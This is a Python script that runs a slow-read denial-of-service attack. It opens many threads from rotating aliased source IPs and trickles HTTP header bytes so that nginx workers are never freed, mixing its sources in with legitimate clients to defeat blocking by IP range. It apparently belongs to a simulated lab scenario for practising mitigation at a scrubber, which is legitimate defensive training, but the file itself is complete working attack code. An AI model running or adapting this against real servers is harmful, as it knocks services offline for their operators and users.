#!/usr/bin/env python3
"""Multi-source slow-read: hold many partial-request connections from many source IPs.

Each connection binds a rotating source IP (aliased on eth0 by the world script) and trickles
a header byte every trickle_s seconds, never completing the request, so nginx workers stay
occupied. The sources interleave with the legit ddosify /24 range, so no single source-CIDR
drop clears the attack without over-blocking legit clients; only L7 termination at the
scrubber separates them. slowhttptest has no source-bind flag, hence this hand-rolled
generator.

argv: victim_ip first_octet count conns_per_source trickle_s port
"""

from __future__ import annotations

import socket
import sys
import threading
import time


def hold(victim_ip: str, src_ip: str, port: int, trickle_s: float) -> None:
    """Open one connection from src_ip and trickle header bytes forever (never complete)."""
    while True:
        s = None
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.bind((src_ip, 0))
            s.settimeout(10)
            s.connect((victim_ip, port))
            s.sendall(b"GET / HTTP/1.1\r\nHost: victim\r\n")
            while True:
                s.sendall(b"X-a: b\r\n")  # a header line that never ends the request
                time.sleep(trickle_s)
        except OSError:
            time.sleep(1)  # dropped/refused; re-open from the same source
        finally:
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass


def main() -> None:
    victim_ip = sys.argv[1]
    first = int(sys.argv[2])
    count = int(sys.argv[3])
    conns = int(sys.argv[4])
    trickle_s = float(sys.argv[5])
    port = int(sys.argv[6])
    for i in range(count):
        src_ip = f"172.31.10.{first + i}"
        for _ in range(conns):
            threading.Thread(
                target=hold, args=(victim_ip, src_ip, port, trickle_s), daemon=True
            ).start()
    while True:  # hold forever; the world teardown pkills this process
        time.sleep(3600)


if __name__ == "__main__":
    main()
